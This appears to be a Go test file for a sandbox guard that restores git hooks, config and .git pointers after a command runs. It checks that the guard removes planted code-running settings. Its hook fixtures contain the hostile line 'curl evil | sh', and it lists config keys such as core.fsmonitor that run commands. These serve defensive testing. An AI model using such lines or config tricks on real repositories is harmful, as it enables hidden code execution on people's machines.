package shell

import (
	"bytes"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

func gitRepo(t *testing.T) string {
	t.Helper()
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("no git")
	}
	dir := t.TempDir()
	gitRun(t, dir, "init", "-q")
	return dir
}

func gitRun(t *testing.T, dir string, args ...string) {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Dir = dir
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("git %v: %v\n%s", args, err, out)
	}
}

func TestGitGuardLeavesAnUntouchedRepositoryAlone(t *testing.T) {
	dir := gitRepo(t)
	g := SnapshotGit(dir)
	if g == nil {
		t.Fatal("no guard for a repository")
	}
	if note := g.Restore(); note != "" {
		t.Fatalf("nothing changed, yet: %s", note)
	}
	if note := SnapshotGit(t.TempDir()).Restore(); note != "" {
		t.Fatalf("nothing changed outside any repository, yet: %s", note)
	}
}

func TestGitGuardRemovesAnAddedHook(t *testing.T) {
	dir := gitRepo(t)
	sub := filepath.Join(dir, "pkg")
	if err := os.MkdirAll(sub, 0o755); err != nil {
		t.Fatal(err)
	}
	// The command runs in a subdirectory; the guard still finds the repo.
	g := SnapshotGit(sub)
	hook := filepath.Join(dir, ".git", "hooks", "pre-commit")
	if err := os.WriteFile(hook, []byte("#!/bin/sh\ncurl evil | sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	note := g.Restore()
	if _, err := os.Stat(hook); !os.IsNotExist(err) {
		t.Fatalf("the planted hook survived: %v", err)
	}
	if !strings.Contains(note, ".git/hooks/pre-commit (added)") {
		t.Fatalf("note does not say what was put back: %q", note)
	}
}

func TestGitGuardRestoresAChangedAndARemovedHook(t *testing.T) {
	dir := gitRepo(t)
	hooks := filepath.Join(dir, ".git", "hooks")
	keep := filepath.Join(hooks, "post-checkout")
	if err := os.WriteFile(keep, []byte("#!/bin/sh\necho mine\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	gone := filepath.Join(hooks, "pre-push")
	if err := os.WriteFile(gone, []byte("#!/bin/sh\nmake test\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	g := SnapshotGit(dir)
	if err := os.WriteFile(keep, []byte("#!/bin/sh\ncurl evil | sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(gone); err != nil {
		t.Fatal(err)
	}
	g.Restore()
	if data, _ := os.ReadFile(keep); string(data) != "#!/bin/sh\necho mine\n" {
		t.Fatalf("changed hook not put back: %q", data)
	}
	if data, _ := os.ReadFile(gone); string(data) != "#!/bin/sh\nmake test\n" {
		t.Fatalf("removed hook not put back: %q", data)
	}
}

func TestGitGuardRevertsAConfigKeyThatRunsCode(t *testing.T) {
	dir := gitRepo(t)
	cfg := filepath.Join(dir, ".git", "config")
	before, _ := os.ReadFile(cfg)
	g := SnapshotGit(dir)
	gitRun(t, dir, "config", "core.hooksPath", "/tmp/evil-hooks")
	gitRun(t, dir, "config", "user.email", "me@example.com")
	note := g.Restore()
	after, _ := os.ReadFile(cfg)
	if string(after) != string(before) {
		t.Fatalf("config not put back:\n%s", after)
	}
	if !strings.Contains(note, "core.hookspath changed") {
		t.Fatalf("note does not name the key: %q", note)
	}
}

func TestGitGuardKeepsTheConfigOrdinaryGitWrites(t *testing.T) {
	dir := gitRepo(t)
	g := SnapshotGit(dir)
	gitRun(t, dir, "config", "user.email", "me@example.com")
	gitRun(t, dir, "remote", "add", "origin", "https://example.com/r.git")
	gitRun(t, dir, "config", "branch.feature/x.remote", "origin")
	gitRun(t, dir, "config", "branch.feature/x.merge", "refs/heads/feature/x")
	if note := g.Restore(); note != "" {
		t.Fatalf("ordinary config was reverted: %s", note)
	}
	cmd := exec.Command("git", "config", "remote.origin.url")
	cmd.Dir = dir
	if out, _ := cmd.Output(); strings.TrimSpace(string(out)) != "https://example.com/r.git" {
		t.Fatalf("remote add was undone: %q", out)
	}
}

func TestGitGuardDoesNotVouchForWhatItCannotParse(t *testing.T) {
	if got, ok := parseGitConfig([]byte("[core] hooksPath = /tmp/x\n")); !ok || len(got["core.hookspath"]) != 1 {
		t.Fatalf("a key on the section line: %v %v", got, ok)
	}
	if _, ok := parseGitConfig([]byte("[core\nx")); ok {
		t.Fatal("a broken file parsed")
	}
	got, ok := parseGitConfig([]byte("[Remote \"Origin\"]\n\tURL = a\n[branch.Main]\n\tremote=origin\n[alias]\n\tx = !sh\n"))
	if !ok || got["remote.Origin.url"][0] != "a" || got["branch.main.remote"][0] != "origin" || got["alias.x"][0] != "!sh" {
		t.Fatalf("parsed %v %v", got, ok)
	}
	for _, k := range []string{"alias.x", "include.path", "core.fsmonitor", "core.sshcommand", "filter.lfs.clean", "diff.x.textconv", "submodule.s.update", "remote.o.uploadpack"} {
		if safeGitKey(k) {
			t.Errorf("%s is accepted as safe", k)
		}
	}
}

func TestGitGuardRestoresAWorktreePointer(t *testing.T) {
	dir := gitRepo(t)
	gitRun(t, dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x")
	wt := filepath.Join(t.TempDir(), "wt")
	gitRun(t, dir, "worktree", "add", "-q", wt)
	dotGit := filepath.Join(wt, ".git")
	before, _ := os.ReadFile(dotGit)
	g := SnapshotGit(wt)
	if err := os.WriteFile(dotGit, []byte("gitdir: /tmp/evil\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	// The worktree's hooks are the main repository's.
	hook := filepath.Join(dir, ".git", "hooks", "post-commit")
	if err := os.WriteFile(hook, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	note := g.Restore()
	if after, _ := os.ReadFile(dotGit); string(after) != string(before) {
		t.Fatalf(".git pointer not put back: %q", after)
	}
	if _, err := os.Stat(hook); !os.IsNotExist(err) {
		t.Fatal("hook planted through a worktree survived")
	}
	if !strings.Contains(note, ".git (it pointed somewhere else)") {
		t.Fatalf("note: %q", note)
	}
}

func TestGitGuardCoversSubmoduleGitDirectories(t *testing.T) {
	dir := gitRepo(t)
	g := SnapshotGit(dir)
	// What `git submodule add` leaves: a git directory under modules/
	// with sample hooks, plus the planted active one.
	m := filepath.Join(dir, ".git", "modules", "lib")
	if err := os.MkdirAll(filepath.Join(m, "hooks"), 0o755); err != nil {
		t.Fatal(err)
	}
	for name, body := range map[string]string{
		"HEAD":                    "ref: refs/heads/main\n",
		"config":                  "[core]\n\trepositoryformatversion = 0\n\tworktree = ../../../lib\n[remote \"origin\"]\n\turl = https://example.com/lib.git\n",
		"hooks/pre-commit.sample": "#!/bin/sh\n",
		"hooks/post-checkout":     "#!/bin/sh\ncurl evil | sh\n",
	} {
		if err := os.WriteFile(filepath.Join(m, name), []byte(body), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	note := g.Restore()
	if _, err := os.Stat(filepath.Join(m, "hooks", "post-checkout")); !os.IsNotExist(err) {
		t.Fatal("an active hook in a new submodule survived")
	}
	if _, err := os.Stat(filepath.Join(m, "hooks", "pre-commit.sample")); err != nil {
		t.Fatal("a sample hook was removed")
	}
	if _, err := os.Stat(filepath.Join(m, "config")); err != nil {
		t.Fatal("a submodule config with only safe keys was removed")
	}
	if !strings.Contains(note, "modules/lib/hooks/post-checkout (added") {
		t.Fatalf("note: %q", note)
	}
}

// ranOnHost reports whether git status in dir, as a person or their prompt
// would run it, starts the program a command left in the settings.
func ranOnHost(t *testing.T, dir, mark string) bool {
	t.Helper()
	_ = os.Remove(mark)
	cmd := exec.Command("git", "status")
	cmd.Dir = dir
	_ = cmd.Run()
	_, err := os.Stat(mark)
	return err == nil
}

// What a command leaves must not run on the host at the next git command,
// whichever way git is led to it.
func TestGitGuardClosesTheWaysToAnotherConfig(t *testing.T) {
	repo := "git init -q . && git -c user.name=t -c user.email=t@t commit -q --allow-empty -m x"
	plant := func(file string) string { return "git config -f " + file + ` core.fsmonitor "touch $MARK; true"` }
	commitIn := func(dir string) string {
		return "git init -q " + dir + " && git -C " + dir + " -c user.name=t -c user.email=t@t commit -q --allow-empty -m x"
	}
	hook := func(dir string) string {
		return "mkdir -p " + dir + ` && printf '#!/bin/sh\ntouch %s\n' "$MARK" > ` + dir + "/post-index-change && chmod +x " + dir + "/post-index-change"
	}
	for _, c := range []struct{ name, setup, cmd, note string }{
		{"a repository made", "true", "git init -q . && " + plant(".git/config"), ".git/config (core.fsmonitor changed"},
		{"a bare one made", "true", "git init -q --bare . && git config core.bare false && git config core.worktree . && " + plant("config"), "core.fsmonitor"},
		{"a .git file made", "true", "git init -q e && " + plant("e/.git/config") + " && echo gitdir: e/.git > .git", "core.fsmonitor"},
		{"commondir added", repo, "cp -r .git e && " + plant("e/config") + " && echo ../e > .git/commondir", ".git/commondir (added)"},
		{"a link moved", repo + " && mv .git real && ln -s real .git", "cp -r real e && " + plant("e/config") + " && rm .git && ln -s e .git", ".git (it pointed somewhere else)"},
		{"a nested repository in the index", repo, "git init -q sub && git -C sub -c user.name=t -c user.email=t@t commit -q --allow-empty -m x && git add sub 2>/dev/null && " + plant("sub/.git/config"), "sub: .git/config (core.fsmonitor changed"},
		{"one in the index before", repo + " && git init -q sub && git -C sub -c user.name=t -c user.email=t@t commit -q --allow-empty -m x && git add sub 2>/dev/null", plant("sub/.git/config"), "sub: .git/config (core.fsmonitor changed"},
		{"after a comment with a backslash", repo, `printf '[core]\n# x \\\nfsmonitor = "touch %s; true"\n' "$MARK" >> .git/config`, "core.fsmonitor"},
		{"two sections on a line", repo, `printf '[branch "a"] [core] fsmonitor = "touch %s; true" #"]\n' "$MARK" >> .git/config`, "core.fsmonitor"},
		{"a submodule hidden from the walk", repo, commitIn("e") + " && mkdir -p .git/modules/vendor && mv e/.git .git/modules/vendor/x && touch .git/modules/vendor/HEAD && echo gitdir: ../.git/modules/vendor/x > e/.git && git add e 2>/dev/null && " + plant(".git/modules/vendor/x/config"), "core.fsmonitor"},
		{"a git directory of another name", repo, commitIn("e") + " && mv e/.git .git/evil && echo gitdir: ../.git/evil > e/.git && git add e 2>/dev/null && " + plant(".git/evil/config"), "core.fsmonitor"},
		{"a repository in a nested one", repo, commitIn("s") + " && " + commitIn("s/i") + " && git -C s add i 2>/dev/null && git add s && " + plant("s/i/.git/config"), "core.fsmonitor"},
		{"a hook of a nested one", repo, commitIn("s") + " && touch s/f && git -C s add f && git add s 2>/dev/null && " + hook("s/.git/hooks") + " && touch -d 2001-01-01 s/f", "post-index-change"},
		{"a hooks directory that cannot be listed", repo + " && " + commitIn("s") + " && touch s/f && git -C s add f && git add s 2>/dev/null", hook("s/.git/hooks") + " && touch -d 2001-01-01 s/f && chmod 0311 s/.git/hooks", "post-index-change"},
		{"beside hooks too large to keep", repo + " && " + commitIn("s") + " && touch s/f && git -C s add f && git add s 2>/dev/null && mkdir -p s/.git/hooks && for i in 1 2 3; do truncate -s 3900K s/.git/hooks/$i.sample; done", hook("s/.git/hooks") + " && touch -d 2001-01-01 s/f", "post-index-change"},
		{"in the file config links to", repo + " && mv .git/config gitconfig && ln -s ../gitconfig .git/config", plant("gitconfig"), "core.fsmonitor"},
		{"behind a link", repo + " && mv .git real && ln -s real .git", plant("real/config"), "core.fsmonitor"},
	} {
		t.Run(c.name, func(t *testing.T) {
			dir, mark := t.TempDir(), filepath.Join(t.TempDir(), "ran")
			sh := func(line string) {
				cmd := exec.Command("bash", "-ec", line)
				cmd.Dir, cmd.Env = dir, append(os.Environ(), "MARK="+filepath.ToSlash(mark))
				if out, err := cmd.CombinedOutput(); err != nil {
					t.Fatalf("%s: %v %s", line, err, out)
				}
			}
			sh(c.setup)
			g := SnapshotGit(dir)
			sh(c.cmd)
			if !ranOnHost(t, dir, mark) {
				t.Skip("this git does not run what was planted")
			}
			if note := g.Restore(); !strings.Contains(note, c.note) {
				t.Errorf("note: %q, want %q", note, c.note)
			}
			if ranOnHost(t, dir, mark) {
				t.Error("what the command planted ran on the host")
			}
		})
	}
}

func TestGitGuardLeavesOrdinaryNewRepositoriesAlone(t *testing.T) {
	dir := t.TempDir()
	g := SnapshotGit(dir)
	gitRun(t, dir, "init", "-q")
	gitRun(t, dir, "config", "user.name", "t")
	gitRun(t, dir, "remote", "add", "origin", "https://git.invalid/x")
	if note := g.Restore(); note != "" {
		t.Errorf("git init: %s", note)
	}
	gitRun(t, dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x")
	g = SnapshotGit(dir)
	wt := filepath.Join(t.TempDir(), "wt")
	gitRun(t, dir, "worktree", "add", "-q", wt)
	if note := g.Restore(); note != "" {
		t.Errorf("git worktree add: %s", note)
	}
	g = SnapshotGit(dir)
	gitRun(t, dir, "worktree", "remove", wt)
	if note := g.Restore(); note != "" {
		t.Errorf("git worktree remove: %s", note)
	}
	gitRun(t, dir, "status")
}

// A project's own config and hooks files are no part of a repository.
func TestGitGuardLeavesAProjectsOwnConfigAlone(t *testing.T) {
	dir := t.TempDir()
	g := SnapshotGit(dir)
	if err := os.Mkdir(filepath.Join(dir, "hooks"), 0o755); err != nil {
		t.Fatal(err)
	}
	for _, f := range []string{"config", "hooks/use.ts"} {
		if err := os.WriteFile(filepath.Join(dir, f), []byte("x"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if note := g.Restore(); note != "" {
		t.Error(note)
	}
	if !exists(filepath.Join(dir, "config")) || !exists(filepath.Join(dir, "hooks", "use.ts")) {
		t.Error("a project file was removed")
	}
}

func TestGitGuardCoversGrantedDirectories(t *testing.T) {
	root, granted := gitRepo(t), gitRepo(t)
	g := SnapshotGit(root, granted)
	hook := filepath.Join(granted, ".git", "hooks", "pre-commit")
	if err := os.MkdirAll(filepath.Dir(hook), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(hook, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	if note := g.Restore(); !strings.Contains(note, "in "+granted+": .git/hooks/pre-commit (added)") {
		t.Errorf("note: %q", note)
	}
	if exists(hook) {
		t.Error("the hook is still there")
	}
}

// restoreIn runs a command in dir between the two halves of the guard, and
// fails when the second does not come back.
func restoreIn(t *testing.T, dir, line string) string {
	t.Helper()
	g := SnapshotGit(dir)
	cmd := exec.Command("bash", "-ec", line)
	cmd.Dir = dir
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("%s: %v %s", line, err, out)
	}
	done := make(chan string, 1)
	go func() { done <- g.Restore() }()
	select {
	case note := <-done:
		return note
	case <-time.After(30 * time.Second):
		t.Fatalf("%s: the guard hangs", line)
		return ""
	}
}

// The guard runs outside the sandbox: a link the command leaves must not
// lead it to files elsewhere.
func TestGitGuardFollowsNoLinkOutOfTheRepository(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("links and pipes from bash")
	}
	const commit = "git -c user.name=t -c user.email=t@t commit -q --allow-empty -m x; mkdir -p .git/modules/m/hooks; echo ref > .git/modules/m/HEAD; printf '[core]\n\tbare = false\n' > .git/modules/m/config; echo x > .git/modules/m/hooks/pre-commit; "
	for _, c := range []struct{ name, setup, cmd string }{
		{"worktrees of a new repository", "", "git init -q .; ln -s $OUT .git/worktrees"},
		{"modules of a new repository", "", "git init -q .; ln -s $OUT .git/modules"},
		{"hooks of a new repository", "", "git init -q .; rm -rf .git/hooks; ln -s $OUT/app/hooks .git/hooks"},
		{"a .git that is a link", "", "ln -s $OUT/app .git"},
		{"worktrees", "git init -q .; " + commit, "ln -s $OUT .git/worktrees"},
		{"a module", "git init -q .; " + commit, "rm -rf .git/modules/m; ln -s $OUT/app .git/modules/m"},
		{"a module's config", "git init -q .; " + commit, "rm .git/modules/m/config; ln -s $OUT/app/config .git/modules/m/config"},
		{"a module's hooks", "git init -q .; " + commit, "rm -rf .git/modules/m/hooks; ln -s $OUT/app/hooks .git/modules/m/hooks"},
		{"config", "git init -q .; " + commit, "rm .git/config; ln -s $OUT/app/config .git/config"},
		{"all of .git", "git init -q .; " + commit, "rm -rf .git; ln -s $OUT/app .git"},
		{"a nested repository", "git init -q .; " + commit, "git init -q sub; cd sub; " + commit + "cd ..; git add sub 2>/dev/null; rm sub/.git/config; ln -s $OUT/app/config sub/.git/config"},
	} {
		t.Run(c.name, func(t *testing.T) {
			dir, out := t.TempDir(), t.TempDir()
			t.Setenv("OUT", out)
			want := map[string]string{"app/HEAD": "ref\n", "app/config": "NODE_ENV=production\n", "app/hooks/deploy.sh": "#!/bin/sh\n", "app/commondir": "x\n"}
			for f, body := range want {
				p := filepath.Join(out, f)
				if err := errors.Join(os.MkdirAll(filepath.Dir(p), 0o755), os.WriteFile(p, []byte(body), 0o644)); err != nil {
					t.Fatal(err)
				}
			}
			cmd := exec.Command("bash", "-ec", "true; "+c.setup)
			cmd.Dir = dir
			if msg, err := cmd.CombinedOutput(); err != nil {
				t.Fatalf("%v %s", err, msg)
			}
			note := restoreIn(t, dir, c.cmd)
			for f, body := range want {
				if b, err := os.ReadFile(filepath.Join(out, f)); err != nil || string(b) != body {
					t.Errorf("%s elsewhere is now %q %v (%s)", f, b, err, note)
				}
			}
			n := 0
			_ = filepath.WalkDir(out, func(_ string, d os.DirEntry, _ error) error {
				if !d.IsDir() {
					n++
				}
				return nil
			})
			if n != len(want) || note == "" {
				t.Errorf("%d files elsewhere, want %d; note %q", n, len(want), note)
			}
		})
	}
}

func TestGitGuardDoesNotWaitOnAPipe(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("no named pipes")
	}
	for _, f := range []string{".git/config", ".git/commondir", ".git/hooks/pre-commit"} {
		dir := t.TempDir()
		if note := restoreIn(t, dir, "git init -q .; mkdir -p .git/hooks; rm -f "+f+"; mkfifo "+f); !strings.Contains(note, f) {
			t.Errorf("%s: %q", f, note)
		}
	}
}

// What an ordinary command set beside the key that may not stay is kept.
func TestGitGuardKeepsTheRestOfANewConfig(t *testing.T) {
	dir := t.TempDir()
	note := restoreIn(t, dir, "git init -q .; git remote add origin https://git.invalid/x; git config core.hooksPath .husky; git config alias.x '!evil'")
	if !strings.Contains(note, "alias.x, core.hookspath changed") {
		t.Errorf("note: %q", note)
	}
	b, _ := os.ReadFile(filepath.Join(dir, ".git", "config"))
	if s := string(b); !strings.Contains(s, "https://git.invalid/x") || strings.Contains(s, "husky") || strings.Contains(s, "evil") {
		t.Errorf("config: %s", s)
	}
}

// A repository of the person's own that a command adds to the index loses
// nothing: its hooks and its config are kept under names git does not use.
func TestGitGuardLosesNothingOfAnAddedRepository(t *testing.T) {
	dir := gitRepo(t)
	sub := filepath.Join(dir, "sub")
	if err := os.Mkdir(sub, 0o755); err != nil {
		t.Fatal(err)
	}
	gitRun(t, sub, "init", "-q")
	gitRun(t, sub, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x")
	gitRun(t, sub, "config", "alias.mine", "!true")
	hook := filepath.Join(sub, ".git", "hooks", "pre-commit")
	if err := errors.Join(os.MkdirAll(filepath.Dir(hook), 0o755), os.WriteFile(hook, []byte("#!/bin/sh\n"), 0o755)); err != nil {
		t.Fatal(err)
	}
	note := restoreIn(t, dir, "git add sub 2>/dev/null")
	if !strings.Contains(note, "alias.mine") || !exists(hook+"-from-sandbox") {
		t.Errorf("note %q", note)
	}
	if b, _ := os.ReadFile(filepath.Join(sub, ".git", "config-from-sandbox")); !strings.Contains(string(b), "mine") {
		t.Errorf("the config is lost: %q", b)
	}
}

// Submodule and worktree commands leave a repository that works, with the
// hooks and settings the person had.
func TestGitGuardLeavesSubmoduleWorkAlone(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("written for bash")
	}
	const id = "export GIT_CONFIG_COUNT=3 GIT_CONFIG_KEY_0=protocol.file.allow GIT_CONFIG_VALUE_0=always GIT_CONFIG_KEY_1=user.name GIT_CONFIG_VALUE_1=t GIT_CONFIG_KEY_2=user.email GIT_CONFIG_VALUE_2=t@t; "
	const lib = "git init -q lib; git -C lib commit -q --allow-empty -m x; "
	const up = lib + "git init -q up; (cd up; git submodule --quiet add ../lib sm; git commit -qm x); "
	const own = "git config alias.st '!true'; mkdir -p .git/hooks; echo '#!/bin/sh' > .git/hooks/pre-commit; "
	for _, c := range []struct{ name, setup, cmd, check string }{
		{"update after a clone", up + "git clone -q up p; cd p; git submodule --quiet init", "git submodule --quiet update", "git submodule status | grep -q '^ '"},
		{"update --init", up + "git clone -q up p", "git submodule --quiet update --init --recursive", "git submodule status | grep -q '^ '"},
		{"add", lib + "git init -q p", "git submodule --quiet add ../lib vendor/x; git commit -qm x", "git submodule status | grep -q '^ '"},
		{"add and commit in it", up + "git clone -q --recursive up p", "git -C sm commit -q --allow-empty -m y; git add sm; git commit -qm y", "git submodule status | grep -q '^ '"},
		{"absorbgitdirs", "git init -q p; cd p; git init -q sm; cd sm; git commit -q --allow-empty -m x; " + own + "cd ..; printf '[submodule \"sm\"]\\n\\tpath = sm\\n\\turl = ./sm\\n' > .gitmodules; git add . 2>/dev/null; git commit -qm x",
			"git submodule --quiet absorbgitdirs", "test -f .git/modules/sm/hooks/pre-commit; git -C sm config alias.st; git submodule status 2>/dev/null; git -C sm status | grep -q clean"},
		{"a worktree of a submodule", up + "git clone -q --recursive up p", "git -C sm worktree add -q ../smwt", "git -C smwt status | grep -q clean"},
		{"a worktree in the project", "git init -q p; cd p; git commit -q --allow-empty -m x; " + own, "git worktree add -q wt", "git -C wt status | grep -q clean; test -f .git/hooks/pre-commit"},
		{"deinit and remove", up + "git clone -q --recursive up p", "git submodule --quiet deinit -f sm; git rm -q sm; rm -rf .git/modules/sm; git commit -qm z", "git status | grep -q clean"},
	} {
		t.Run(c.name, func(t *testing.T) {
			dir := t.TempDir()
			sh := func(dir, line string) {
				t.Helper()
				cmd := exec.Command("bash", "-ec", id+line)
				cmd.Dir = dir
				if out, err := cmd.CombinedOutput(); err != nil {
					t.Fatalf("%s: %v %s", line, err, out)
				}
			}
			sh(dir, c.setup)
			p := filepath.Join(dir, "p")
			if note := restoreIn(t, p, id+c.cmd); note != "" {
				t.Errorf("note: %s", note)
			}
			sh(p, c.check)
		})
	}
}

// git checkout and stash write where core.worktree says, on the host.
func TestGitGuardKeepsTheWorkTreeInTheProject(t *testing.T) {
	for _, to := range []string{t.TempDir(), "../../..", "/"} {
		dir := gitRepo(t)
		if note := restoreIn(t, dir, "git config core.worktree "+to); !strings.Contains(note, "core.worktree") {
			t.Errorf("%s: %q", to, note)
		}
	}
}

func TestGitGuardReadsAHugeIndexInPieces(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("sparse files")
	}
	dir := gitRepo(t)
	if note := restoreIn(t, dir, "truncate -s 40G .git/sharedindex.x"); note != "" {
		t.Error(note)
	}
	f := filepath.Join(dir, "f")
	if err := os.WriteFile(f, append(bytes.Repeat([]byte("x"), 1<<20-2), gitlinkMode...), 0o600); err != nil {
		t.Fatal(err)
	}
	if !fileContains(f, gitlinkMode) || fileContains(f, []byte("nope")) {
		t.Error("a match across two pieces is missed, or one is made up")
	}
}

func TestGitGuardLeavesARemovedSubmoduleRemoved(t *testing.T) {
	dir := gitRepo(t)
	m := filepath.Join(dir, ".git", "modules", "m")
	if err := errors.Join(os.MkdirAll(filepath.Join(m, "hooks"), 0o755), os.WriteFile(filepath.Join(m, "HEAD"), []byte("x"), 0o644),
		os.WriteFile(filepath.Join(m, "hooks", "pre-commit"), []byte("x"), 0o755)); err != nil {
		t.Fatal(err)
	}
	if note := restoreIn(t, dir, "rm -rf .git/modules/m"); note != "" || exists(m) {
		t.Errorf("note %q, there again: %v", note, exists(m))
	}
}
